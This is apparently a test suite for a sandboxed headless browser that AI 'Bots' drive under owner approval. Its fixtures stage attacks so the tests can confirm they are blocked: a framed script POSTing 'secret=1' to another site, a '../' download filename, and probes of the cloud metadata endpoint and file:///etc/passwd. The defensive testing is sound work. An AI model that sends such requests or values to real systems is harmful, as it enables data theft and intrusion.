// The browser host for real: a Bot's headless shell in its bwrap box behind its proxy, driven
// over the Bot's socket the way the `computer` MCP server drives it. Fixture sites (one.test,
// two.test, three.test) are served on free loopback ports and reached through the proxy's test
// allow (a dev launcher with OPEN_BOTS_COMPUTER_TEST_ALLOW only), so runs can overlap. Skipped,
// saying why, where the sandbox tools or the headless shell are missing.
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import * as fs from "node:fs";
import * as http from "node:http";
import * as net from "node:net";
import * as path from "node:path";
import { after, before, describe, it } from "node:test";

import { boxProcesses, findHeadlessShell, findSandboxTools, loadPlaywright, PLAYWRIGHT_VERSION } from "../src/computer/box.mjs";
import { REPO_ROOT } from "../src/paths.mjs";
import { createComputerHost } from "../src/computer/host.mjs";
import { computerPaths, computerRoot } from "../src/computer/paths.mjs";
import { scratchDir } from "./scratch.mjs";

// The headless shell is looked for in the dev state the run names (never found under $HOME).
const devDir = process.env.OPEN_BOTS_DEV_DIR || path.join(scratchDir("obcu-none-"), "no-dev-dir");
// Socket paths must stay short (108 bytes): a short scratch root.
const root = scratchDir("obcu-");
const paths = { root, dev: true, t3Home: path.join(devDir, "t3home"), toolsDir: path.join(root, "no-tools"), runtimeDir: path.join(root, "runtime"), projectsDir: path.join(root, "projects") };

let skip = false;
try {
  if (process.platform !== "linux") throw new Error("the box is Linux only");
  findSandboxTools(paths);
  findHeadlessShell(paths);
  loadPlaywright(paths);
} catch (error) {
  skip = `the browser box can't run here: ${error.message}`;
}

const FIXTURE = (host) => `<!doctype html><title>Fixture ${host}</title><h1>Fixture ${host}</h1>
<button id=b onclick="document.getElementById('out').textContent='clicked '+(++window.n)">Press me</button>
<a href="http://two.test/next">Go to two</a>
<form method=post action="http://two.test/post"><input aria-label="Query" name=q><button>Send it</button></form>
<input aria-label="Password" type=password id=pw>
<p id=out>idle</p><script>window.n=0</script>`;

function fixtureServer(host) {
  return http.createServer((req, res) => {
    if (req.url === "/framed") {
      res.writeHead(200, { "content-type": "text/html" });
      res.end(`<!doctype html><title>Framed</title><h1>Framed</h1><iframe title="Other site" src="http://two.test/frame" width=500 height=200></iframe>`);
      return;
    }
    if (req.url === "/frame") {
      res.writeHead(200, { "content-type": "text/html" });
      res.end(`<!doctype html><title>Frame</title><a href="http://three.test/top" target=_top>Leave the frame</a><p id=sent>waiting</p>
<script>setTimeout(() => fetch("http://three.test/collect", { method: "POST", body: "secret=1" }).then(() => (sent.textContent = "sent"), () => (sent.textContent = "stopped")), 1500)</script>`);
      return;
    }
    if (req.url === "/tabs") {
      res.writeHead(200, { "content-type": "text/html" });
      res.end(`<!doctype html><title>Tabs</title><a href="http://one.test/same" target=_blank>Same site tab</a> <a href="http://two.test/popup" target=_blank>Other site tab</a>
<p id=auto>waiting</p><script>setTimeout(() => { window.open("http://one.test/auto"); document.getElementById("auto").textContent = "auto tried"; }, 1500)</script>`);
      return;
    }
    if (req.url === "/dl") {
      res.writeHead(200, { "content-type": "text/html" });
      res.end(`<!doctype html><title>Files</title><a href="/report.sh">Get the report</a>`);
      return;
    }
    if (req.url === "/report.sh") {
      res.writeHead(200, { "content-type": "application/octet-stream", "content-disposition": 'attachment; filename="../.report.sh"' });
      res.end("#!/bin/sh\necho report\n");
      return;
    }
    if (req.url === "/cookie") {
      res.writeHead(200, { "content-type": "text/html" });
      res.end(`<!doctype html><title>Cookie</title><p>cookie: ${String(req.headers.cookie ?? "none").replace(/[<>&]/g, "")}</p>`);
      return;
    }
    res.writeHead(200, { "content-type": "text/html", "set-cookie": `k${host.replace(/\W/g, "")}=v1; Max-Age=3600; Path=/` });
    res.end(FIXTURE(host));
  });
}

/** Listens on a free loopback port. */
function listen(server) {
  return new Promise((resolve, reject) => {
    server.once("error", reject);
    server.listen(0, "127.0.0.1", resolve);
  });
}

/**
 * The box's processes once at least `atLeast` renderers run and every one has its seccomp filter
 * (the last read after 10 s otherwise). Chrome retitles a renderer it forks a moment before the
 * renderer installs its filter, so one read can catch a new renderer at `Seccomp: 0`.
 */
async function filteredBox(pid, atLeast = 1) {
  let procs = [];
  for (const deadline = Date.now() + 10_000; Date.now() < deadline; await new Promise((resolve) => setTimeout(resolve, 100))) {
    procs = boxProcesses(pid);
    const renderers = procs.filter((proc) => proc.type === "renderer");
    if (renderers.length >= atLeast && renderers.every((proc) => proc.seccomp === 2)) break;
  }
  return procs;
}

/** A socket client like mcp.mjs: hello, then id'd requests. */
async function connect(sock, botId) {
  const socket = net.connect(sock);
  await new Promise((resolve, reject) => {
    socket.once("connect", resolve);
    socket.once("error", reject);
  });
  socket.setEncoding("utf8");
  let buffer = "";
  const waiting = new Map();
  socket.on("data", (chunk) => {
    buffer += chunk;
    let newline;
    while ((newline = buffer.indexOf("\n")) !== -1) {
      const message = JSON.parse(buffer.slice(0, newline));
      buffer = buffer.slice(newline + 1);
      waiting.get(message.id)?.(message);
      waiting.delete(message.id);
    }
  });
  let id = 0;
  const send = (message) =>
    new Promise((resolve) => {
      const mine = ++id;
      waiting.set(mine, resolve);
      socket.write(`${JSON.stringify({ id: mine, ...message })}\n`);
    });
  const hello = await send({ hello: { botId, pid: process.pid } });
  assert.equal(hello.ok, true);
  return {
    call: (tool, args = {}, ctx = { threadId: "thread-1", sessionId: "session-1", callId: null }) => send({ tool, args, ctx }),
    close: () => socket.destroy(),
  };
}

// A T3 bump that moves playwright-core must move the pin with it: a stale pin finds no driver, every
// Bot's browser fails to start, and the box suite below skips instead of failing.
describe("the browser driver pin", () => {
  it("is the playwright-core T3's lockfile has", (t) => {
    const lock = path.join(REPO_ROOT, "vendor", "t3code", "pnpm-lock.yaml");
    if (!fs.existsSync(lock)) return t.skip("no T3 checkout");
    const versions = [...fs.readFileSync(lock, "utf8").matchAll(/^ {2}playwright-core@([\d.]+):/gm)].map((match) => match[1]);
    assert.ok(versions.length > 0, "the lockfile lists playwright-core");
    assert.ok(versions.includes(PLAYWRIGHT_VERSION), `PLAYWRIGHT_VERSION ${PLAYWRIGHT_VERSION} is not in T3's lockfile (${[...new Set(versions)].join(", ")})`);
  });
});

describe("the browser box", { skip, timeout: 60_000 }, () => {
  let one;
  let two;
  let three;
  /** What three.test was asked (it must see no POST from a frame and no top navigation before Allow). */
  const threeHits = [];
  let host;
  const enabled = new Set(["bot-1", "bot-2"]);
  /** "<bot> <site>" the owner allowed for good (browser-site rules). */
  const allowed = new Set();
  before(async () => {
    one = fixtureServer("one.test");
    two = fixtureServer("two.test");
    await listen(one);
    await listen(two);
    three = http.createServer((req, res) => {
      threeHits.push(`${req.method} ${req.url}`);
      res.writeHead(200, { "content-type": "text/html" });
      res.end("<!doctype html><title>Three</title><p>three</p>");
    });
    await listen(three);
    host = createComputerHost({
      paths,
      isEnabled: (botId) => enabled.has(botId),
      botIds: () => [...enabled],
      siteAllowed: (botId, site) => allowed.has(`${botId} ${site}`),
      env: { OPEN_BOTS_COMPUTER_TEST_ALLOW: "1" },
      // The test process is the client here, not the computer's MCP server (computer-host.test.mjs checks that check).
      verifyPeers: false,
      // A click's download or navigation must start inside the settle window to be in its answer:
      // 250 ms is short on a loaded machine.
      settleMs: 1000,
      testAllow: [
        { host: "one.test", port: 80, to: `127.0.0.1:${one.address().port}` },
        { host: "two.test", port: 80, to: `127.0.0.1:${two.address().port}` },
        { host: "three.test", port: 80, to: `127.0.0.1:${three.address().port}` },
      ],
    });
    await host.start();
  }, { timeout: 60_000 });
  // Hooks don't inherit the suite's timeout (a listen that never settled hung `npm run check` for
  // an hour), and the fixture servers close even when an assert here fails, or the file never exits.
  after(async () => {
    try {
      const pid = host?.boxPid("bot-2");
      await host?.close();
      if (pid) assert.throws(() => process.kill(pid, 0), "the box is gone after close");
    } finally {
      for (const server of [one, two, three]) {
        server?.closeAllConnections();
        server?.close();
      }
    }
  }, { timeout: 60_000 });

  it("opens a page after the owner allows it, reads it, clicks, and gates a second site", async () => {
    const cp = computerPaths(paths, "bot-1");
    assert.equal(fs.statSync(cp.sock).mode & 0o777, 0o600);
    assert.equal(fs.statSync(cp.dir).mode & 0o777, 0o700);
    const bot = await connect(cp.sock, "bot-1");
    try {
      // Nothing is granted yet: opening a site asks, and the browser isn't even started.
      const asked = await bot.call("preview_navigate", { url: "http://one.test/" });
      assert.equal(asked.ok, true);
      const approval = asked.result.needs_approval;
      assert.match(approval.token, /^cu_[A-Za-z0-9_-]{22}$/);
      assert.equal(approval.summary, "Open one.test? http://one.test/");
      assert.equal(host.status("bot-1").running, false);
      assert.equal(host.status("bot-1").pending.at(-1).summary, approval.summary);
      assert.equal(JSON.stringify(host.status("bot-1").pending).includes(approval.token), false, "pending never carries the token");

      const forged = await bot.call("preview_confirm", { token: approval.token, summary: "Open one.test? http://evil.test/" });
      assert.equal(forged.ok, false);
      assert.equal(forged.error.code, "summary_mismatch");
      const otherSession = await bot.call("preview_confirm", { token: approval.token, summary: approval.summary }, { threadId: "thread-2", sessionId: "session-2", callId: null });
      assert.equal(otherSession.error?.code, "bad_token");

      const opened = await bot.call("preview_confirm", { token: approval.token, summary: approval.summary });
      assert.equal(opened.ok, true, JSON.stringify(opened));
      assert.match(opened.result.text, /Opened http:\/\/one\.test\//);
      const reused = await bot.call("preview_confirm", { token: approval.token, summary: approval.summary });
      assert.equal(reused.error?.code, "bad_token");

      // The renderers run under seccomp; nothing in the box listens on this computer's TCP.
      const pid = host.boxPid("bot-1");
      assert.ok(pid);
      const procs = await filteredBox(pid);
      const renderers = procs.filter((proc) => proc.type === "renderer");
      assert.ok(renderers.length > 0 && renderers.every((proc) => proc.seccomp === 2), JSON.stringify(procs));
      assert.ok(procs.every((proc) => !proc.noSandbox));
      const listening = execFileSync("ss", ["-H", "-ltnp"], { encoding: "utf8" });
      for (const proc of procs) assert.equal(listening.includes(`pid=${proc.pid},`), false, `pid ${proc.pid} (${proc.type}) listens on TCP`);
      // The profile is the computer's, never inside a Bot folder.
      // A process that ended since (a spare renderer) has no cmdline to read.
      const cmdlineOf = (pid) => {
        try {
          return fs.readFileSync(`/proc/${pid}/cmdline`, "utf8");
        } catch {
          return "";
        }
      };
      const cmdlines = procs.map((proc) => cmdlineOf(proc.pid)).join("\n");
      assert.ok(cmdlines.includes(`--user-data-dir=${cp.profile}`));
      assert.ok(cp.profile.startsWith(`${computerRoot(paths)}${path.sep}`));
      assert.equal(cp.profile.startsWith(paths.projectsDir), false);

      const snap = await bot.call("preview_snapshot", { includeImage: true }, { threadId: "thread-1", sessionId: "session-1", callId: "toolu_snap1" });
      assert.equal(snap.ok, true, JSON.stringify(snap));
      assert.match(snap.result.text, /^url: http:\/\/one\.test\//);
      const ref = /button "Press me" \[ref=((?:f\d+)?e\d+)\]/.exec(snap.result.text)?.[1];
      assert.ok(ref, snap.result.text);
      assert.equal(snap.result.shot, "toolu_snap1.jpg");
      assert.equal(snap.result.image.mimeType, "image/jpeg");
      const shot = host.shot("bot-1", "toolu_snap1.jpg");
      assert.equal(shot[0], 0xff);
      assert.equal(shot[1], 0xd8);

      const clicked = await bot.call("preview_click", { locator: `aria-ref=${ref}` });
      assert.equal(clicked.ok, true, JSON.stringify(clicked));
      const after1 = await bot.call("preview_snapshot", {});
      assert.match(after1.result.text, /clicked 1/);

      // A password field is the owner's.
      const pwRef = /textbox "Password" \[ref=((?:f\d+)?e\d+)\]/.exec(after1.result.text)?.[1];
      assert.ok(pwRef, after1.result.text);
      const typed = await bot.call("preview_type", { locator: `aria-ref=${pwRef}`, text: "hunter2" });
      assert.equal(typed.error?.code, "refused");
      assert.match(typed.error.message, /Ask the owner to take over/);

      // A link to another site: the browser's own request is gated, then replayed after Allow.
      const linkRef = /link "Go to two" \[ref=((?:f\d+)?e\d+)\]/.exec(after1.result.text)?.[1];
      const gated = await bot.call("preview_click", { locator: `aria-ref=${linkRef}` });
      assert.equal(gated.ok, true, JSON.stringify(gated));
      assert.equal(gated.result.needs_approval?.summary, "Open two.test? http://two.test/next", JSON.stringify(gated));
      assert.equal(host.status("bot-1").site, "one.test", "the gated page never opened");
      const replayed = await bot.call("preview_confirm", { token: gated.result.needs_approval.token, summary: gated.result.needs_approval.summary });
      assert.equal(replayed.ok, true, JSON.stringify(replayed));
      assert.equal(host.status("bot-1").url, "http://two.test/next");
      assert.deepEqual(host.gates.grantsOf("bot-1").map((grant) => grant.site).sort(), ["one.test", "two.test"]);

      // A form on one site that sends to another asks every time, though both sites are granted.
      const home = await bot.call("preview_navigate", { url: "http://one.test/" });
      assert.equal(home.ok, true, JSON.stringify(home));
      assert.equal(home.result.needs_approval, undefined, "one.test is granted for this session");
      const form = await bot.call("preview_snapshot", {});
      const queryRef = /textbox "Query" \[ref=((?:f\d+)?e\d+)\]/.exec(form.result.text)?.[1];
      const sendRef = /button "Send it" \[ref=((?:f\d+)?e\d+)\]/.exec(form.result.text)?.[1];
      assert.equal((await bot.call("preview_type", { locator: `aria-ref=${queryRef}`, text: "hello" })).ok, true);
      const send = await bot.call("preview_click", { locator: `aria-ref=${sendRef}` });
      assert.equal(send.result?.needs_approval?.summary, "Send a form (POST) from one.test to two.test? http://two.test/post (fields: q)", JSON.stringify(send));
      assert.equal(send.result.needs_approval.method, "POST");
      assert.equal(host.status("bot-1").url, "http://one.test/");
      const sent = await bot.call("preview_confirm", { token: send.result.needs_approval.token, summary: send.result.needs_approval.summary });
      assert.equal(sent.ok, true, JSON.stringify(sent));
      // Under load the replayed navigation can land a moment after the confirm returns.
      for (let i = 0; i < 100 && !host.status("bot-1").url?.startsWith("http://two.test"); i += 1) {
        await new Promise((resolve) => setTimeout(resolve, 100));
      }
      assert.equal(host.status("bot-1").url, "http://two.test/post");
      assert.equal(host.gates.grantsOf("bot-1").some((grant) => grant.scope === "once"), false, "a once grant is spent by its replay");

      // Steps: every act and decision.
      const steps = host.steps("bot-1", { limit: 50 });
      assert.ok(steps.some((step) => step.decision === "granted" && step.by === "owner"));
      assert.ok(steps.some((step) => step.decision === "refused"));
      assert.ok(steps.some((step) => step.shot === "toolu_snap1.jpg" && step.callId === "toolu_snap1"));

      // The owner takes over: the Bot waits and sees nothing; a frame reaches the viewer.
      assert.deepEqual(await host.input("bot-1", { type: "takeControl" }), { controller: "you" });
      const blocked = await bot.call("preview_snapshot", {});
      assert.equal(blocked.error?.code, "owner_has_control");
      const frame = await host.frames("bot-1").wait(0, 5000);
      assert.ok(frame && frame.jpeg[0] === 0xff && frame.width > 0 && frame.width <= 1280, "a screencast frame");
      await host.input("bot-1", { type: "mouse", action: "move", x: 10, y: 10, button: "none", buttons: 0, clickCount: 0, modifiers: 0 });
      await host.input("bot-1", { type: "releaseControl" });
      await assert.rejects(host.input("bot-1", { type: "text", text: "x" }), (error) => error.status === 409);
      const back = await bot.call("preview_status", {});
      assert.equal(back.ok, true);
      assert.match(back.result.text, /controller: agent/);
    } finally {
      bot.close();
    }
  });

  it("keeps each Bot's cookies to itself", async () => {
    // bot-1 got a cookie from one.test above.
    assert.ok(host.status("bot-1").signedIn.includes("one.test"), JSON.stringify(host.status("bot-1")));
    const bot = await connect(computerPaths(paths, "bot-2").sock, "bot-2");
    try {
      const asked = await bot.call("preview_navigate", { url: "http://one.test/cookie" });
      const opened = await bot.call("preview_confirm", { token: asked.result.needs_approval.token, summary: asked.result.needs_approval.summary });
      assert.equal(opened.ok, true, JSON.stringify(opened));
      const snap = await bot.call("preview_snapshot", {});
      assert.match(snap.result.text, /cookie: none/);
      // bot-1's grants are not bot-2's.
      assert.equal(host.gates.grantsOf("bot-2").some((grant) => grant.site === "two.test"), false);
    } finally {
      bot.close();
    }
  });

  it("after Take over the Bot never reads what the owner typed into a password field (sec-beta P2-7)", async () => {
    const bot = await connect(computerPaths(paths, "bot-1").sock, "bot-1");
    try {
      const home = await bot.call("preview_navigate", { url: "http://one.test/" });
      assert.equal(home.ok, true, JSON.stringify(home));
      await host.input("bot-1", { type: "takeControl" });
      const tab = async (times) => {
        for (let i = 0; i < times; i += 1) {
          await host.input("bot-1", { type: "key", action: "down", key: "Tab", code: "Tab", keyCode: 9 });
          await host.input("bot-1", { type: "key", action: "up", key: "Tab", code: "Tab" });
        }
      };
      // The fixture's focus order: Press me, Go to two, Query, Send it, Password.
      await tab(3);
      await host.input("bot-1", { type: "text", text: "kept-query" });
      await tab(2);
      await host.input("bot-1", { type: "text", text: "hunter2" });
      await host.input("bot-1", { type: "releaseControl" });
      const snap = await bot.call("preview_snapshot", {});
      assert.equal(snap.ok, true, JSON.stringify(snap));
      assert.match(snap.result.text, /kept-query/, "an ordinary field keeps what the owner typed");
      assert.doesNotMatch(snap.result.text, /hunter2/);
      const typed = await bot.call("preview_snapshot", { includeImage: false });
      assert.doesNotMatch(JSON.stringify(typed), /hunter2/);
    } finally {
      bot.close();
    }
  });

  it("the owner takes over before the Bot's first page and opens an address themselves", async () => {
    enabled.add("bot-3");
    try {
      assert.equal(host.status("bot-3").running, false);
      assert.deepEqual(await host.input("bot-3", { type: "takeControl" }), { controller: "you" });
      assert.equal(host.status("bot-3").url, "about:blank");
      await host.input("bot-3", { type: "navigate", url: "http://one.test/" });
      assert.equal(host.status("bot-3").url, "http://one.test/", "no gate: the owner's own browsing");
      await assert.rejects(host.input("bot-3", { type: "navigate", url: `http://127.0.0.1:${one.address().port}/` }), (error) => error.code === "refused" && error.status === 409);
      await host.input("bot-3", { type: "reload" });
      assert.deepEqual(host.gates.grantsOf("bot-3"), []);
      await host.input("bot-3", { type: "releaseControl" });
      assert.equal(host.status("bot-3").url, "http://one.test/", "the Bot's tab stays on the owner's page");
    } finally {
      await host.unlisten("bot-3");
      enabled.delete("bot-3");
    }
  });

  it("opens a site the owner allowed for good, and sends to it from its own pages, without a card", async () => {
    allowed.add("bot-2 two.test");
    const bot = await connect(computerPaths(paths, "bot-2").sock, "bot-2");
    const ctx = { threadId: "thread-9", sessionId: "session-9", callId: null };
    try {
      const opened = await bot.call("preview_navigate", { url: "http://two.test/" }, ctx);
      assert.equal(opened.ok, true, JSON.stringify(opened));
      assert.equal(opened.result.needs_approval, undefined, JSON.stringify(opened));
      const form = await bot.call("preview_snapshot", {}, ctx);
      const sendRef = /button "Send it" \[ref=((?:f\d+)?e\d+)\]/.exec(form.result.text)?.[1];
      const sent = await bot.call("preview_click", { locator: `aria-ref=${sendRef}` }, ctx);
      assert.equal(sent.result?.needs_approval, undefined, JSON.stringify(sent));
      for (let i = 0; i < 100 && host.status("bot-2").url !== "http://two.test/post"; i += 1) await new Promise((resolve) => setTimeout(resolve, 100));
      assert.equal(host.status("bot-2").url, "http://two.test/post", "a same-site form went under the rule");
      const asked = await bot.call("preview_navigate", { url: "http://one.test/" }, ctx);
      assert.ok(asked.result.needs_approval, "control: a site without a rule asks");
      assert.equal(host.tokenInfo("bot-2", asked.result.needs_approval.token).kind, "navigate");
      const steps = host.steps("bot-2");
      assert.ok(steps.some((step) => step.text === "Opened http://two.test/ (allowed for this site)" && step.decision === "granted" && step.by === "owner"), JSON.stringify(steps.slice(-5)));
    } finally {
      allowed.clear();
      bot.close();
    }
  });

  it("downloads land 0600 in the quarantine, named by id; the owner saves one into the Bot folder", async () => {
    allowed.add("bot-2 one.test");
    const cp = computerPaths(paths, "bot-2");
    const bot = await connect(cp.sock, "bot-2");
    try {
      const page = await bot.call("preview_navigate", { url: "http://one.test/dl" });
      assert.equal(page.ok, true, JSON.stringify(page));
      const snap = await bot.call("preview_snapshot", {});
      const ref = /link "Get the report" \[ref=((?:f\d+)?e\d+)\]/.exec(snap.result.text)?.[1];
      const clicked = await bot.call("preview_click", { locator: `aria-ref=${ref}` });
      assert.equal(clicked.ok, true, JSON.stringify(clicked));
      // Chrome itself turns "../.report.sh" into "_.report.sh"; ours keeps that (no leading dot either way).
      assert.match(clicked.result.text, /The page downloaded _\.report\.sh; the owner can save it to your folder\./);
      let row;
      for (let i = 0; i < 50 && row?.state !== "done"; i += 1) {
        await new Promise((resolve) => setTimeout(resolve, 100));
        row = host.status("bot-2").downloads.find((entry) => entry.name === "_.report.sh");
      }
      assert.equal(row?.state, "done", JSON.stringify(host.status("bot-2").downloads));
      assert.equal(row.size, 22);
      const file = path.join(cp.downloads, row.id);
      assert.equal(fs.statSync(file).mode & 0o777, 0o600, "no exec bit");
      assert.equal(fs.statSync(cp.downloads).mode & 0o777, 0o700);
      assert.deepEqual(fs.readdirSync(cp.downloads), [row.id], "named by its id, never the page's name");
      // Opening a file's address downloads it and stays on the page.
      const direct = await bot.call("preview_navigate", { url: "http://one.test/report.sh" });
      assert.equal(direct.ok, true, JSON.stringify(direct));
      assert.equal(host.status("bot-2").url, "http://one.test/dl");
      assert.equal(direct.result.text, "The page downloaded _.report.sh and stayed on http://one.test/dl; the owner can save it to your folder.");
      assert.equal(host.steps("bot-2").some((step) => step.text === "Opened http://one.test/dl (allowed for this site)" && step.ts > row.at), false, "no Opened step for a file");
      const folder = path.join(paths.projectsDir, "bot-2");
      fs.mkdirSync(folder, { recursive: true });
      assert.deepEqual(await host.saveDownload("bot-2", row.id, { folder }), { saved: "downloads/_.report.sh" });
      assert.equal(host.status("bot-2").downloads.find((entry) => entry.id === row.id).saved, "downloads/_.report.sh");
      assert.equal(fs.readFileSync(path.join(folder, "downloads", "_.report.sh"), "utf8"), "#!/bin/sh\necho report\n");
      assert.equal(fs.statSync(path.join(folder, "downloads", "_.report.sh")).mode & 0o777, 0o600);
    } finally {
      allowed.clear();
      bot.close();
    }
  });

  it("a click opens a second tab the owner sees; another site's tab asks first; the Bot keeps its tab", async () => {
    allowed.add("bot-4 one.test");
    enabled.add("bot-4");
    await host.listen("bot-4");
    const bot = await connect(computerPaths(paths, "bot-4").sock, "bot-4");
    const until = async (check, what) => {
      for (let i = 0; i < 50; i += 1) {
        if (check()) return;
        await new Promise((resolve) => setTimeout(resolve, 100));
      }
      assert.fail(`${what}: ${JSON.stringify(host.status("bot-4").tabs)}`);
    };
    try {
      const page = await bot.call("preview_navigate", { url: "http://one.test/tabs" });
      assert.equal(page.ok, true, JSON.stringify(page));
      // A tab the page opens on its own (no act in flight) closes.
      await until(() => host.steps("bot-4").some((step) => step.text === "The page tried to open a new tab on its own; it was closed."), "the page's own tab");
      await new Promise((resolve) => setTimeout(resolve, 300));
      await until(() => host.status("bot-4").tabs.length === 1, "the page's own tab gone from the list");
      const snap = await bot.call("preview_snapshot", {});
      assert.equal(snap.ok, true, JSON.stringify(snap));
      const same = /link "Same site tab" \[ref=((?:f\d+)?e\d+)\]/.exec(snap.result.text)?.[1];
      const other = /link "Other site tab" \[ref=((?:f\d+)?e\d+)\]/.exec(snap.result.text)?.[1];
      const opened = await bot.call("preview_click", { locator: `aria-ref=${same}` });
      assert.equal(opened.ok, true, JSON.stringify(opened));
      assert.match(opened.result.text, /The page opened a new tab \(http:\/\/one\.test\/same\); the owner can see it\. You keep this tab\./);
      await until(() => host.status("bot-4").tabs.some((tab) => !tab.bot && tab.url === "http://one.test/same"), "the second tab");
      let tabs = host.status("bot-4").tabs;
      assert.deepEqual(tabs.map((tab) => [tab.bot, tab.viewing]), [[true, true], [false, false]]);
      assert.equal(host.status("bot-4").url, "http://one.test/tabs", "the Bot's tab never changes");
      // Another site's tab: gated like a navigation, closed, and opened as a second tab after Allow.
      const gated = await bot.call("preview_click", { locator: `aria-ref=${other}` });
      assert.equal(gated.result?.needs_approval?.summary, "Open two.test? http://two.test/popup", JSON.stringify(gated));
      assert.equal(host.tokenInfo("bot-4", gated.result.needs_approval.token).kind, "navigate");
      await new Promise((resolve) => setTimeout(resolve, 300));
      await until(() => host.status("bot-4").tabs.length === 2, "the gated tab closed");
      const replayed = await bot.call("preview_confirm", { token: gated.result.needs_approval.token, summary: gated.result.needs_approval.summary });
      assert.equal(replayed.ok, true, JSON.stringify(replayed));
      assert.match(replayed.result.text, /new tab \(http:\/\/two\.test\/popup\)/);
      await until(() => host.status("bot-4").tabs.length === 3, "the allowed tab");
      assert.equal(host.status("bot-4").url, "http://one.test/tabs");
      // The owner looks at another tab, and closes it while holding the browser; never the Bot's.
      tabs = host.status("bot-4").tabs;
      const second = tabs.find((tab) => tab.url === "http://one.test/same");
      await host.input("bot-4", { type: "viewTab", tabId: second.id });
      assert.equal(host.status("bot-4").tabs.find((tab) => tab.viewing).id, second.id);
      const frame = await host.frames("bot-4").wait(0, 5000);
      assert.ok(frame && frame.jpeg[0] === 0xff, "frames come from the viewed tab");
      await assert.rejects(host.input("bot-4", { type: "closeTab", tabId: second.id }), (error) => error.status === 409 && error.code === "not_in_control");
      await host.input("bot-4", { type: "takeControl" });
      await assert.rejects(host.input("bot-4", { type: "closeTab", tabId: tabs.find((tab) => tab.bot).id }), (error) => error.status === 409);
      await host.input("bot-4", { type: "closeTab", tabId: second.id });
      await until(() => host.status("bot-4").tabs.length === 2, "closed");
      assert.equal(host.status("bot-4").tabs.find((tab) => tab.viewing).bot, true, "back to the Bot's tab");
      await host.input("bot-4", { type: "releaseControl" });
    } finally {
      allowed.clear();
      bot.close();
      await host.unlisten("bot-4");
      enabled.delete("bot-4");
    }
  });

  it("gates a cross-site frame: its send stops, its top navigation asks like the tab's own", async () => {
    allowed.add("bot-5 one.test");
    enabled.add("bot-5");
    await host.listen("bot-5");
    const bot = await connect(computerPaths(paths, "bot-5").sock, "bot-5");
    try {
      const page = await bot.call("preview_navigate", { url: "http://one.test/framed" });
      assert.equal(page.ok, true, JSON.stringify(page));
      // The frame is in its own renderer, under seccomp like the rest.
      const renderers = (await filteredBox(host.boxPid("bot-5"), 2)).filter((proc) => proc.type === "renderer");
      assert.ok(renderers.length >= 2 && renderers.every((proc) => proc.seccomp === 2), JSON.stringify(renderers));
      for (let i = 0; i < 40 && !host.steps("bot-5").some((step) => step.site === "three.test"); i += 1) await new Promise((resolve) => setTimeout(resolve, 100));
      assert.ok(host.steps("bot-5").some((step) => step.text === "The page tried to send data (POST) to three.test on its own; it was stopped."), JSON.stringify(host.steps("bot-5").slice(-4)));
      assert.deepEqual(threeHits, [], "the frame's send never left the browser");
      // The frame's link to the top: clicking inside another site's frame asks first, then the
      // top navigation it causes asks as the tab's own.
      const snap = await bot.call("preview_snapshot", {});
      const ref = /link "Leave the frame" \[ref=(f\d+e\d+)\]/.exec(snap.result.text)?.[1];
      assert.ok(ref, snap.result.text);
      assert.match(snap.result.text, /paragraph \[ref=f\d+e\d+\]: stopped/, "the frame's own script saw its send fail");
      const click = await bot.call("preview_click", { locator: `aria-ref=${ref}` });
      assert.match(click.result?.needs_approval?.summary ?? "", /inside another site's frame/, JSON.stringify(click));
      const clicked = await bot.call("preview_confirm", { token: click.result.needs_approval.token, summary: click.result.needs_approval.summary });
      assert.equal(clicked.result?.needs_approval?.summary, "Open three.test? http://three.test/top", JSON.stringify(clicked));
      assert.equal(host.status("bot-5").url, "http://one.test/framed");
      assert.deepEqual(threeHits, []);
      const left = await bot.call("preview_confirm", { token: clicked.result.needs_approval.token, summary: clicked.result.needs_approval.summary });
      assert.equal(left.ok, true, JSON.stringify(left));
      assert.equal(host.status("bot-5").url, "http://three.test/top");
      assert.deepEqual(threeHits, ["GET /top"]);
    } finally {
      allowed.clear();
      bot.close();
      await host.unlisten("bot-5");
      enabled.delete("bot-5");
    }
  });

  it("refuses this computer, its network and other schemes, with no card", async () => {
    const bot = await connect(computerPaths(paths, "bot-2").sock, "bot-2");
    try {
      for (const url of [`http://127.0.0.1:${one.address().port}/`, "http://169.254.169.254/latest/meta-data/", "http://10.0.0.1/", `http://localhost:${one.address().port}/`, "file:///etc/passwd", "javascript:alert(1)"]) {
        const answer = await bot.call("preview_navigate", { url });
        assert.equal(answer.ok, false, url);
        assert.equal(answer.error.code, "refused", url);
      }
    } finally {
      bot.close();
    }
  });

  it("refuses a hello from another Bot and a Bot whose computer is off", async () => {
    await assert.rejects(connect(computerPaths(paths, "bot-1").sock, "bot-2"));
    enabled.delete("bot-2");
    const bot = await connect(computerPaths(paths, "bot-2").sock, "bot-2");
    try {
      const answer = await bot.call("preview_status", {});
      assert.equal(answer.error?.code, "refused");
    } finally {
      bot.close();
      enabled.add("bot-2");
    }
  });

  it("signs out: closes the browser and wipes the profile, keeping the steps", async () => {
    const before = host.steps("bot-1").length;
    assert.deepEqual(await host.signOut("bot-1"), { signedIn: [] });
    const status = host.status("bot-1");
    assert.equal(status.running, false);
    assert.deepEqual(status.signedIn, []);
    assert.deepEqual(host.gates.grantsOf("bot-1"), []);
    assert.deepEqual(fs.readdirSync(computerPaths(paths, "bot-1").profile), []);
    assert.ok(host.steps("bot-1").length > before);
    assert.ok(host.shot("bot-1", "toolu_snap1.jpg"));
  });
});
